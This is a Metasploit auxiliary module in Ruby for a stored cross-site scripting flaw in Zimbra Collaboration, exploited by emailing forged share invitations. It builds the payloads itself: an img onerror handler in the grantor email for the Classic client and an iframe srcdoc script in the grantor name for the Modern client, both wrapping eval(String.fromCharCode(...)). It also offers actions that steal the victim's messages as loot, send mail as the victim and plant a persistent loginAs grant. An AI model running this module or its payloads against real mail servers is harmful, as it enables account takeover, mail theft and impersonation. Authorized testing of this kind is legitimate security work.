# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'uri'
require 'msf/core/exploit/remote/http/zimbra/xss'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpServer
  include Msf::Exploit::Remote::SMTPDeliver
  include Msf::Exploit::Remote::HTTP::Zimbra::Xss
  prepend Msf::Exploit::Remote::AutoCheck

  MAX_JAVASCRIPT_BYTES = 65_536
  MAX_LINK_NAME_BYTES = 320
  # Bound each String.fromCharCode argument list for the browser engine.
  UTF16_CHUNK_UNITS = 4096

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Zimbra Collaboration Forged Share Invitation Stored XSS',
        'Description' => %q{
          Zimbra Collaboration promotes an unauthenticated email part with the
          xml/x-zimbra-share media type to an actionable share invitation without
          establishing its provenance. Classic and Modern then pass different raw
          grantor fields to separate HTML renderers when the recipient clicks
          Accept Share, executing attacker-controlled JavaScript before backend
          share acceptance.

          The Classic target carries an image handler in grantor.email and requires
          an empty grantor.name to select that unencoded fallback. The Modern target
          carries an unsandboxed iframe srcdoc document in grantor.name. Neither
          target needs a valid grantor, grantee, item identifier, or actual share.

          PROBE navigates the affected tab to this module's tokenized HTTP listener
          and creates a vulnerability record only after the callback. CUSTOM sends
          supplied JavaScript but treats SMTP acceptance as delivery evidence only.
          READ_MAIL collects complete messages as loot, SEND_MAIL sends from the
          victim account, and GRANT_LOGINAS creates a persistent mailbox grant.
          Zimbra releases before 10.1.21 are affected; 10.1.21 encodes the selected
          grantor field in both clients.
        },
        'Author' => [
          'Crypto-Cat' # Discovery, research, PoC, and module implementation
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-93641'],
          ['CVE', '2026-93642'],
          ['URL', 'https://www.rapid7.com/blog/post/ve-calendar-forgery-and-stored-xss-in-zimbra-part-2/'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93641.md'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93642.md']
        ],
        'Actions' => [
          ['PROBE', { 'Description' => 'Deliver XSS and wait for an independent browser callback' }],
          ['CUSTOM', { 'Description' => 'Deliver operator-supplied JavaScript without callback verification' }]
        ] + Msf::Exploit::Remote::HTTP::Zimbra::Xss::ACTIONS,
        'DefaultAction' => 'PROBE',
        'DefaultOptions' => {
          'RPORT' => 25,
          'MAILFROM' => nil,
          'SUBJECT' => 'Shared folder invitation',
          'AutoCheck' => false
        },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [EVENT_DEPENDENT],
          'SideEffects' => [IOC_IN_LOGS, ARTIFACTS_ON_DISK, CONFIG_CHANGES, SCREEN_EFFECTS]
        }
      )
    )

    register_options(
      [
        OptEnum.new('CLIENT', [true, 'Affected web client for the forged invitation', 'CLASSIC', %w[CLASSIC MODERN]]),
        OptString.new('HEADER_FROM', [false, 'Ordinary RFC From address; defaults to MAILFROM']),
        OptString.new('PAYLOAD_DOMAIN', [false, 'Domain appended to the Classic grantor-email payload; defaults to the MAILFROM domain'], conditions: ['CLIENT', '==', 'CLASSIC']),
        OptString.new('GRANTOR_EMAIL', [false, 'Ordinary grantor email stored by the Modern target; defaults to HEADER_FROM'], conditions: ['CLIENT', '==', 'MODERN']),
        OptString.new('LINK_NAME', [true, 'Displayed forged share name', 'Shared Documents']),
        OptString.new('JAVASCRIPT', [false, 'JavaScript used by CUSTOM'], conditions: ['ACTION', '==', 'CUSTOM']),
        OptPath.new('JAVASCRIPT_FILE', [false, 'File containing JavaScript used by CUSTOM'], conditions: ['ACTION', '==', 'CUSTOM']),
        OptBool.new('EXIT_ON_CALLBACK', [true, 'Finish PROBE after its first valid callback', true], conditions: ['ACTION', '==', 'PROBE'])
      ]
    )
    # SMTPDeliver registers RHOST separately, but inline console targets use RHOSTS.
    deregister_options('RHOSTS', 'RHOST')
    register_options([Opt::RHOSTS(nil, true, 'The single SMTP relay for mail delivery')])
  end

  def validate
    targets = Msf::RhostsWalker.new(datastore['RHOSTS'], datastore)
    if targets.to_enum.take(2).length > 1
      raise Msf::OptionValidateError, { 'RHOSTS' => 'Specify exactly one SMTP relay.' }
    end

    super
  end

  def check
    reason = option_error
    return Msf::Exploit::CheckCode::Unknown(reason) if reason

    cleanup_error = nil
    result = begin
      connect
      if banner.to_s.start_with?('220')
        Msf::Exploit::CheckCode::Unknown('SMTP is reachable; a stored-message browser test is needed to identify Zimbra forged-share XSS')
      else
        Msf::Exploit::CheckCode::Unknown('SMTP did not return a 220 banner')
      end
    rescue IOError, Rex::SocketError, SystemCallError, Timeout::Error, OpenSSL::SSL::SSLError => e
      Msf::Exploit::CheckCode::Unknown("SMTP probe failed: #{e.message.dump}")
    ensure
      begin
        disconnect if connected? || sock
      rescue IOError, Rex::SocketError, SystemCallError, Timeout::Error, OpenSSL::SSL::SSLError => e
        cleanup_error = e
      ensure
        @connected = false
      end
    end
    cleanup_error ? Msf::Exploit::CheckCode::Unknown("SMTP cleanup failed: #{cleanup_error.message.dump}") : result
  end

  def run
    validate_options!

    if action.name == 'PROBE'
      @callback_token = Rex::Text.rand_text_alphanumeric(32)
      @callback_received = false
      @callback_error = nil
      @callback_event = Rex::Sync::Event.new(false, false)
      @callback_mutex = Mutex.new
      zimbra_xss_start_service(0)
      primer
      datastore['EXIT_ON_CALLBACK'] ? @callback_event.wait(nil) : service.wait
      fail_with(Failure::Unknown, "JavaScript executed, but recording its result failed (#{@callback_error.class})") if @callback_error
    elsif zimbra_xss_action?
      @mailbox_reported = false
      print_warning("If the result is interrupted, inspect the loginAs permission for #{datastore['GRANTEE']} before retrying") if action.name == 'GRANT_LOGINAS'
      print_warning("If the result is interrupted, establish that the send has settled, then inspect Sent and #{datastore['RECIPIENT']} before retrying") if action.name == 'SEND_MAIL'
      deliver_stage(zimbra_xss_start)
      print_status("Waiting for the recipient to click Accept Share in #{client_name} and complete the mailbox operation")
      result = zimbra_xss_wait
      fail_with(Failure::UnexpectedReply, "Browser reported #{result[:details]['message'].dump}") if result[:kind] == 'error'

      print_good("#{action.name} completed: #{result[:details].to_json}")
      if action.name == 'GRANT_LOGINAS' && result[:details]['preexisting'] == false && result[:details]['changed'] == true
        print_warning('The loginAs grant remains; confirm it is the grant this run requested before using zimbra_loginas_delegation ACTION REVOKE')
      end
    else
      deliver_stage(custom_javascript)
      print_warning('SMTP acceptance does not independently verify JavaScript execution')
    end
  ensure
    @callback_token = nil
  end

  def primer
    # A URL extracted from the message must not count as script execution.
    callback = "#{(get_uri + '?token=').to_json}+#{@callback_token.reverse.to_json}.split('').reverse().join('')"
    client = modern? ? '/(?:^|\\/)modern(?:\\/|$)/.test(top.location.pathname)' : 'top.appCtxt&&top.ZmAcceptShareDialog'
    deliver_stage("if(#{client}){top.location.href=#{callback}}")
    print_status("Waiting for the recipient to open the message in #{client_name} and click Accept Share")
  end

  def on_request_uri(cli, request)
    if zimbra_xss_action?
      zimbra_xss_on_request(cli, request) do |result|
        service = report_share_service
        if result[:kind] == 'mail'
          path = zimbra_xss_store_loot('zimbra.xss.message', 'message/rfc822', result[:data], "message_#{result[:id].tr(':', '_')}.eml", "#{datastore['MAILTO']} message #{result[:id]}", service: service)
          print_good("Message #{result[:id]} saved to #{path}")
        elsif result[:kind] == 'complete'
          path = zimbra_xss_store_loot('zimbra.xss.result', 'application/json', result[:details].to_json, 'mailbox_result.json', "#{action.name} for #{datastore['MAILTO']}", service: service)
          print_good("Mailbox operation result saved to #{path}")
        end
        unless @mailbox_reported
          report_browser_execution(cli, request, "#{client_name} forged-share JavaScript reported #{action.name} from #{result[:origin]}")
          @mailbox_reported = true
        end
      end
      return
    end
    unless @callback_token && request.method == 'GET' && request.uri == "#{get_resource}?token=#{@callback_token}"
      send_not_found(cli)
      return
    end

    @callback_mutex.synchronize do
      unless @callback_received
        @callback_received = true
        user_agent = request.headers['User-Agent'].to_s
        proof = "#{client_name} forged-share JavaScript callback received from #{cli.peerhost}"
        print_good(user_agent.blank? ? proof : "#{proof} with #{user_agent.dump}")
        begin
          report_browser_execution(cli, request, proof)
        rescue StandardError => e
          @callback_error = e
          elog('Unable to record the Zimbra forged-share callback', error: e)
          @callback_event.set
          raise
        end
      end

      begin
        send_response(
          cli,
          '<!doctype html><meta charset="utf-8"><title>Complete</title>' \
          '<p>You may close this tab.</p>',
          'Cache-Control' => 'no-store'
        )
      ensure
        # A failed acknowledgement must not strand an accepted callback.
        @callback_event.set
      end
    end
  end

  def report_browser_execution(cli, request, proof)
    report_user_agent(cli.peerhost, request) if request.headers['User-Agent'].present?
    service = report_share_service
    report_vuln(
      host: rhost,
      name: "#{client_name} Forged Share Invitation Stored XSS",
      refs: modern? ? ['CVE-2026-93642'] : ['CVE-2026-93641'],
      info: "#{proof}; message recipient #{datastore['MAILTO']}",
      service: service
    )
  end

  def zimbra_xss_service
    report_share_service
  end

  private

  def validate_options!
    reason = option_error
    fail_with(Failure::BadConfig, reason) if reason
  end

  def option_error
    reason = zimbra_xss_option_error
    return reason if reason

    { 'MAILFROM' => MAX_ADDRESS_BYTES, 'MAILTO' => MAX_ADDRESS_BYTES, 'SUBJECT' => MAX_HEADER_TEXT_BYTES, 'LINK_NAME' => MAX_LINK_NAME_BYTES }.each do |name, maximum|
      reason = text_error(datastore[name], name, maximum)
      return reason if reason
    end
    # The Classic grantor-email payload is constructed separately from these ordinary addresses.
    addresses = { 'MAILFROM' => datastore['MAILFROM'], 'MAILTO' => datastore['MAILTO'], 'HEADER_FROM' => header_from }
    addresses['GRANTOR_EMAIL'] = grantor_email if modern?
    addresses.each do |name, value|
      reason = text_error(value, name, MAX_ADDRESS_BYTES)
      return reason if reason
      return "#{name} must be an unquoted ASCII email address with a hostname domain" unless value.ascii_only? && value.match?(URI::MailTo::EMAIL_REGEXP)
    end
    return 'PAYLOAD_DOMAIN must be a valid FQDN' unless modern? || valid_fqdn?(payload_domain)

    if action.name == 'CUSTOM'
      javascript = utf8_text(datastore['JAVASCRIPT'])
      javascript_file = utf8_text(datastore['JAVASCRIPT_FILE'])
      return 'JAVASCRIPT must contain valid UTF-8' if datastore['JAVASCRIPT'] && !javascript
      return 'JAVASCRIPT_FILE must contain valid UTF-8' if datastore['JAVASCRIPT_FILE'] && !javascript_file
      return 'JAVASCRIPT_FILE must not contain a NUL byte' if javascript_file&.include?("\x00")
      return 'Set exactly one of JAVASCRIPT or JAVASCRIPT_FILE for CUSTOM' if javascript.present? == javascript_file.present?
    end

    nil
  end

  def utf8_text(value)
    return unless value.is_a?(String) && value.valid_encoding?

    value.encode(::Encoding::UTF_8)
  rescue ::EncodingError
    nil
  end

  def text_error(value, name, maximum)
    value = utf8_text(value)
    return "#{name} must contain valid UTF-8 text" unless value
    return "#{name} must be nonempty" if value.blank?
    return "#{name} must not contain control or XML-forbidden characters" if value.match?(/[\x00-\x1f\x7f\ufffe\uffff]/)
    return "#{name} must contain at most #{maximum} bytes" if value.bytesize > maximum

    nil
  end

  def header_from
    value = datastore['HEADER_FROM']
    value.nil? || value.empty? ? datastore['MAILFROM'] : value
  end

  def payload_domain
    value = datastore['PAYLOAD_DOMAIN']
    value.nil? || value.empty? ? datastore['MAILFROM'].to_s.rpartition('@').last : value
  end

  def grantor_email
    value = datastore['GRANTOR_EMAIL']
    value.nil? || value.empty? ? header_from : value
  end

  def client_name
    "Zimbra #{datastore['CLIENT'].downcase.capitalize}"
  end

  def modern?
    datastore['CLIENT'] == 'MODERN'
  end

  def valid_fqdn?(value)
    return false unless value.is_a?(String) && value.ascii_only? && value.bytesize <= 253 && value.include?('.')

    value.split('.', -1).all? do |label|
      label.bytesize <= 63 && label.match?(/\A[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?\z/)
    end
  end

  def custom_javascript
    javascript = utf8_text(datastore['JAVASCRIPT'])
    return validate_javascript(javascript) if javascript.present?

    validate_javascript(::File.binread(utf8_text(datastore['JAVASCRIPT_FILE'])).force_encoding(::Encoding::UTF_8))
  rescue SystemCallError => e
    fail_with(Failure::BadConfig, "Could not read JAVASCRIPT_FILE: #{e.message}")
  end

  def validate_javascript(javascript)
    javascript = utf8_text(javascript)
    fail_with(Failure::BadConfig, 'JavaScript must contain valid UTF-8') unless javascript
    fail_with(Failure::BadConfig, 'JavaScript must not be empty') if javascript.blank?
    fail_with(Failure::BadConfig, "JavaScript must contain at most #{MAX_JAVASCRIPT_BYTES} bytes") if javascript.bytesize > MAX_JAVASCRIPT_BYTES

    javascript
  end

  def deliver_stage(javascript)
    javascript = validate_javascript(javascript)
    context = share_context(javascript)
    message = build_message(context)
    message_id = message.header.find('Message-ID')[1]
    print_status("Delivering a forged share invitation for #{client_name} to #{context[:recipient]}")
    begin
      response = zimbra_xss_send_message(message.to_s)
    rescue Msf::Exploit::Remote::HTTP::Zimbra::Xss::SmtpAuthenticationError => e
      fail_with(Failure::NoAccess, e.message)
    rescue IOError, Rex::SocketError, Errno::ECONNRESET, Errno::EPIPE, Timeout::Error, OpenSSL::SSL::SSLError => e
      elog('SMTP delivery was interrupted', error: e)
    end
    if response.blank?
      fail_with(Failure::Unreachable, "SMTP did not confirm delivery of Message-ID #{message_id}; the invitation may already be stored. Inspect #{context[:recipient]} before retrying")
    end
    fail_with(Failure::UnexpectedReply, "SMTP delivery returned #{response.lines.last.to_s.strip.dump}") unless response.start_with?('250')

    zimbra_xss_report_smtp_acceptance
    print_good("SMTP accepted the forged share invitation (#{response.lines.last.to_s.strip.dump})")
  end

  def share_context(javascript)
    encoded = javascript_expression(javascript)
    classic = !modern?
    {
      recipient: datastore['MAILTO'],
      subject: utf8_text(datastore['SUBJECT']),
      header_from: header_from,
      link_name: utf8_text(datastore['LINK_NAME']),
      link_id: rand(256..16_383).to_s,
      grantee_id: SecureRandom.uuid,
      grantor_id: SecureRandom.uuid,
      grantor_email: classic ? "<img src=#{Rex::Text.rand_text_alpha_lower(8)} onerror=#{encoded}>@#{payload_domain}" : grantor_email,
      grantor_name: classic ? '' : %(</b><iframe srcdoc="<script>top.#{encoded}</script>"></iframe><b>)
    }
  end

  def javascript_expression(javascript)
    # Numeric UTF-16 code units survive the Classic attribute and Modern srcdoc
    # layers, including non-ASCII strings and supplementary Unicode characters.
    chunks = javascript.encode(::Encoding::UTF_16BE).unpack('n*').each_slice(UTF16_CHUNK_UNITS).map do |units|
      "String.fromCharCode(#{units.join(',')})"
    end
    "eval(#{chunks.join('+')})"
  end

  def build_message(context)
    message = Rex::MIME::Message.new
    message.mime_defaults
    message.header.set('Content-Type', "multipart/alternative; boundary=\"#{message.bound}\"")
    message.from = context[:header_from]
    message.to = context[:recipient]
    message.subject = context[:subject]
    message.add_part(encoded('A mail folder has been shared with you.'), 'text/plain; charset="utf-8"', 'base64')
    message.add_part(encoded(share_xml(context)), 'xml/x-zimbra-share; charset="utf-8"', 'base64')
    message
  end

  def share_xml(context)
    Nokogiri::XML::Builder.new(encoding: 'UTF-8') do |xml|
      xml.share('xmlns' => 'urn:zimbraShare', 'version' => '0.2', 'action' => 'new') do
        xml.grantee('id' => context[:grantee_id], 'email' => context[:recipient], 'name' => context[:recipient])
        xml.grantor('id' => context[:grantor_id], 'email' => context[:grantor_email], 'name' => context[:grantor_name])
        xml.link('id' => context[:link_id], 'name' => context[:link_name], 'view' => 'message', 'perm' => 'r')
      end
    end.to_xml.gsub("\n", "\r\n")
  end

  def encoded(value)
    Rex::Text.encode_base64(value, "\r\n")
  end

  def report_share_service
    common = { host: rhost, port: rport, proto: 'tcp' }
    tcp_service = common.merge(name: 'tcp', parents: nil)
    report_service(
      common.merge(
        name: 'zimbra-share-smtp',
        info: 'Zimbra xml/x-zimbra-share email processor',
        parents: common.merge(name: 'smtp', parents: tcp_service)
      )
    )
  end
end
